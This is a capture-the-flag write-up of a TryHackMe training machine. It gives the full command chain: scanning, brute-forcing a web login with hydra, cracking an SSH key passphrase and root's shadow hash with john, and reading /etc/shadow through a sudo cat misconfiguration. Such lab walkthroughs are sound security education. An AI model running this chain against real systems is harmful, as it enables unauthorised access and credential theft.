# Brute It

- Room: [TryHackMe | Brute It](https://tryhackme.com/room/bruteit)
- Difficulty: Easy

Step 1: recon with nmap

```bash
nmap -sV -Pn -sC 10.114.171.109
```

The scan shows 2 open ports:

- `22/tcp` - SSH, OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
- `80/tcp` - HTTP, Apache httpd 2.4.29 (Ubuntu)

So the recon answers are: 2 open ports, SSH is OpenSSH 7.6p1, Apache is 2.4.29, and the distribution is Ubuntu.

Step 2: find hidden directories with gobuster

```bash
gobuster dir -u "http://MACHINE_IP/" -w /usr/share/wordlists/dirb/common.txt
```

![gobuster finding /admin and /index.html](images/01-gobuster.png)

Gobuster finds `/admin` and `/index.html`, so the hidden directory is `/admin`.

Step 3: read the page source

Open `http://MACHINE_IP/admin` and view the page source. There is a comment in the HTML that gives away the username:

![the admin login page source with the comment showing the username is admin](images/02-page-source.png)

The comment says: "Hey john, if you do not remember, the username is admin". So the username is `admin`.

Step 4: brute-force the login with hydra

The login form posts to `/admin/index.php` with the fields `user` and `pass`, and it answers "Username or password invalid" when the login fails. That is everything hydra needs:

```bash
hydra -l admin -P rockyou.txt MACHINE_IP http-post-form "/admin/index.php:user=^USER^&pass=^PASS^:F=Username or password invalid" -V
```

Hydra finds the password (blocked out in the screenshots). Log in with `admin` and that password.

Step 5: get the RSA key from the admin panel

After logging in, the panel page says:

![the admin panel page with the note and the link to the key](images/03-admin-panel.png)

"Hello john, finish the development of the site, here's your RSA private key."

Download the key to our machine:

```bash
wget http://MACHINE_IP/admin/panel/id_rsa
```

![the id_rsa private key](images/04-id-rsa.png)

Step 6: crack the key passphrase

The key is encrypted, so convert it to a format john understands and crack it with rockyou:

```bash
/usr/share/john/ssh2john.py id_rsa > idrsa.txt
john idrsa.txt --wordlist=rockyou.txt
```

![john cracking the id_rsa passphrase](images/05-crack-passphrase.png)

Step 7: SSH in as john and take the user flag

Port 22 is open and SSH is running, so we log in with the key and the passphrase:

```bash
chmod 600 id_rsa
ssh john@MACHINE_IP -i id_rsa
```

We get a shell as `john`. Read the user flag:

```bash
cat user.txt
```

![the user flag, blocked out](images/06-user-flag.png)

Step 8: check sudo permissions

```bash
sudo -l
```

![sudo -l showing john can run /bin/cat as root without a password](images/07-sudo-l.png)

`john` can run `/bin/cat` as root without a password. That is enough to read `/etc/shadow`:

```bash
sudo -u root /bin/cat /etc/shadow
```

![the shadow file read as root](images/08-shadow.png)

Step 9: crack root's hash

Check `/etc/passwd` to see the users, then copy root's line from `/etc/shadow` into a file called `hashes` and crack it with john:

```bash
cat /etc/passwd
john hashes --wordlist=rockyou.txt
```

![john cracking the root password hash](images/09-crack-root.png)

Now we have root's password. Switch to root:

```bash
su root
```

Step 10: take the root flag

```bash
cat /root/root.txt
```

![the root flag, blocked out](images/10-root-flag.png)

Done.
